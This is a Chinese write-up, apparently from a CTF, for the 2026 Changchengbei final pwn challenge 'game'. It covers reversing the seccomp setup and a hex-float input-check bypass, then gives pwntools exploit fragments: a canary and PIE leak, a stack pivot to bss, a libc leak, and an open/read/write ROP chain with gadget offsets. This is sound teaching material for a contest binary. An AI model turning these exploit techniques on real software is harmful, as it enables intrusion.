---
赛事: 长城杯·网数智安全大赛（防护赛）总决赛 暨 第十九届全国大学生信息安全竞赛·创新实践能力赛
年份: 2026
阶段: 决赛
题目: game
方向: Pwn（逆向为主 + 栈溢出 ORW）
来源:
  - https://xz.aliyun.com/news/92087
抓取时间: 2026-12-13
完整度: 完整
---

# game

## 题目信息

- 赛事：第三届「长城杯」网数智安全大赛（防护赛）总决赛，2026-04-28 福建福州
- 方向：Pwn（作者原话「重点还是在逆向，核心并不是放在利用上」）
- 附件：`game` 二进制 + `libc.so.6`（`CTF-Archives/2025-ccb-final` release 中的 `pwn-*` 系列之外，本题附件由选手自行留存）

## 一、程序骨架

```c
void __fastcall __noreturn main(int a1, char **a2, char **a3)
{
  setvbuf(stdin, 0, 2, 0);
  setvbuf(stdout, 0, 2, 0);
  setvbuf(stderr, 0, 2, 0);
  alarm(0x3Cu);
  menu();
  seccomp();
  start();
}
```

`start()` 是一个「档案管理」菜单：

```c
void __noreturn start()
{
  p_Unknown_command = start;
  _cyg_profile_func_enter();
  while (1) {
    menu_0();
    n3 = input_0();
    if (n3 == 3) { puts("Goodbye, archivist."); _exit(0); }
    if (n3 > 3) { puts("Unknown command."); }
    else if (n3 == 1) draft(...);
    else { if (n3 != 2) goto LABEL_10; archive(...); }
  }
}
```

即 1 = draft（写草稿）、2 = archive（归档/预览）、3 = exit。

## 二、seccomp 与反编译噪声

本题 seccomp **21 条规则**（同类题常见是 8 条）。逆向时有三个坑：

1. **伪代码参数被合并**。伪代码写成
   ```c
   prog_.len = 21;
   if ( prctl(38, 1, 0, 0, 0, v0, *&prog_.len, &n32) ) ...
   ```
   看着像传了 8 个参数，实际汇编是标准的 5 参数调用：
   ```
   mov r8d, 0
   mov ecx, 0
   mov edx, 0
   mov esi, 1
   mov edi, 26h        ; PR_SET_NO_NEW_PRIVS = 38
   mov eax, 0
   call _prctl
   ```
2. **filter 指针赋值被吞**。汇编里明确有
   ```
   lea rax, [rbp+var_B0]
   mov [rbp+var_C0.filter], rax
   ```
   但伪代码里看不到这一步（被混进传参了）。不还原这条，seccomp 就装不上，调试行为全错。
3. `prctl(22, 2, &prog)`（`PR_SET_SECCOMP, SECCOMP_MODE_FILTER`）在伪代码里同样被 `prctl(38,...)` 的假参数吃掉。

## 三、input 链：浮点数绕过整数校验

`input_0()` → `input1()` + `input2()`：

- `input1()` 用 gets 式的方式往堆上写 **7 字节**；
- `input2()` 用 `strtod` 解析浮点，**禁止字符 `x`**；
- 若解析值 `>= 9.223372036854776e18`（即 `2^63`），走
  `(v - 9.22e18) ^ 0x8000000000000000`，再 `sprintf("%ld")`；
- 最后必须 `judge1(heap, num2) == 1 && !judge(heap, num)` 才把结果赋给目标变量。

### judge1：字符去重判定

在 264 字节的哈希桶里判字符是否重复——要求输入串里**没有重复字符**。

### judge：数值合法性判定

走 `__ctype_b_loc()` 的 `& 0x2000` 位（空白字符）跳空白、允许 `'+'`；只有当串以 `0x`/`0X` 开头、且 `heap[2]` 是 hex（如 `0x1000`）时才调 `__isoc23_strtoull(heap, &v4, 0x10)` 转成十进制字符串返回。

### 绕过点

`judge` 走的是「像整数就转整数」的逻辑，但 `input2` 允许 `strtod` 的浮点语法。构造 **`0X04p-2`** 这种「十六进制浮点」：

- `judge` 看到 `0X` 且第 3 字节 `0` 不满足 hex 判定 → 不转，返回「不是整数」→ `!judge(...)` 为真；
- `strtod("0X04p-2")` = `4 * 2^-2` = `1.0` → 实际得到的数值可控。

同理 `0Xffp-2` = 63.75、`0X30p-1` = 24、`0X54p-2` = 21、`0X60p-1` = 48、`0X74p1` = 232。这就是「菜单选项」与「draft size」全部能指定的原因。

## 四、draft / leak：信息泄露通道

```c
void draft() {
  _BYTE s[24];        // 栈上 0x18 缓冲
  ...
  if (size <= 0xE8) { ... }
  if (preview_size <= 0x30) leak(s, preview_size);
}
```

`leak(s, n)` 逐 8 字节读出栈内容，但**不是直接打印**——先过 `encry()`：

```c
encry(x) -> sub_1320(x)
```

`sub_1320` 要求同时满足

- `!__PAIR16__(BYTE6(x), BYTE7(x))` —— 即高 2 字节为 0；
- `BYTE5(x) > 0x6F`；

也就是 `0x0000700000000000 <= x <= 0x0000ffffffffffff` 时才把 bss 里的 `buf_` 内容打出来。这条限制把「裸栈值」过滤掉了，必须借这条窗口泄**指针的低 6 字节**。

### 影子栈保护

`_cyg_profile_func_exit()` 会校验返回地址：

```c
if (vars0 != 0 && (a1 & 0xFF0000000000) == 0x7F0000000000 && (a1 & 7) == 0)
```

即返回地址必须落在 `0x7f........` 段（libc/ld 区）且 8 字节对齐。这就是为什么要先把执行流搬到 bss、再借 libc 里的 gadget 走，而不能直接 ROP 回程序自身。

## 五、利用链（三阶段）

### 阶段 1：泄 canary + pie

`size = 0X60p-1`（= 48）让 `leak` 越过 `s[24]` 读到 canary 与返回地址：

```
rt("Archive preview:\n")
data = io.recv(8)      # 栈上无关值
data = io.recv(8)
canary = u64(io.recv(8))
pie = ru(6) - 0x21bd   # 返回地址低 6 字节 - 0x21bd = 基址
```

随后用 `size = 0X74p1`（= 232 ≤ 0xE8）写第一段 payload，把栈迁移到 bss：

```python
bss  = elf.bss() + pie
vuln = pie + 0x1F8D          # 回 draft 函数
pay  = b'a'*0x18 + flat(canary, bss+0x200, pie + 0x1140, pie + 0x1A24, 0, vuln)
pay  = pay.ljust(0xe8, b'\0')
```

其中 `pie + 0x1140` 是 `leave; ret` gadget（用来 pivot），`pie + 0x1A24` 处配合做第二次 draft 入口。

### 阶段 2：迁到 bss 泄 libc

第二段 payload 先把返回地址写成 `0x7f0000000000` 过影子栈检查，再用 bss 上的 ROP 链调 `puts`/`write` 泄 GOT：

```python
lib = ru(6) - 0x1b28c0
libc.address = lib
```

（也可走 `__ctype_b_loc@plt` 的 magic gadget 路线拿 libc，作者两法都提到。）

### 阶段 3：ORW 读 /flag

libc gadget 偏移（本题 libc）：

| gadget | 偏移 |
|---|---|
| `pop rax; ret` | `0xdd237` |
| `pop rdi; ret` | `0x10f78b` |
| `pop rsi; ret` | `0x110a7d` |
| `pop rbx; ret` | `0x586e4` |
| `mov rdx, rbx; ...` | `0xb0153` |
| `syscall; ret` | `0x98fb6` |
| `pop rsp; ret` | `0x3c068` |

```python
rax = libc.address + 0xdd237
rdi = libc.address + 0x10f78b
rsi = libc.address + 0x110a7d
rbx = libc.address + 0x586e4
mov_rdx_rbx = libc.address + 0xb0153
syscall = libc.address + 0x98fb6
rsp = libc.address + 0x3c068
```

链的上半段用 `open("/flag", 0)`，下半段用 `read(3, bss+0x400, 0x30)` + `write(1, bss+0x400, ...)`：

```python
flag_addr  = bss
store_addr = bss + 0x400
pay  = flat(rax, 2, rdi, flag_addr, rsi, 0, syscall)
pay += flat(rax, 0, rdi, 3, rsi, store_addr, rbx, 0x30, mov_rdx_rbx, 0, 0, 0, syscall)
pay += flat(rax, 1, rdi, 1, rsi, store_addr, syscall)
s(b'/flag\0\0\0' + pay)
```

最后 `push rbp` 那一步是为了让栈上残留合法的 `rbp`，再次绕开影子栈对 `rbp` 的检查，之后直接拿 flag。

## 完整 exp

见同目录 `exp.py`（原样保留作者脚本，仅补注释）。

## Flag

原文未贴出 flag 字符串（作者只给到 exp 与交互过程）。**flag 需按本 exp 在题目环境上自行跑出**，本整理不臆造。

## 参考

- 先知社区 自然《2026长城杯决赛game题解》2026-05-06 — https://xz.aliyun.com/news/92087
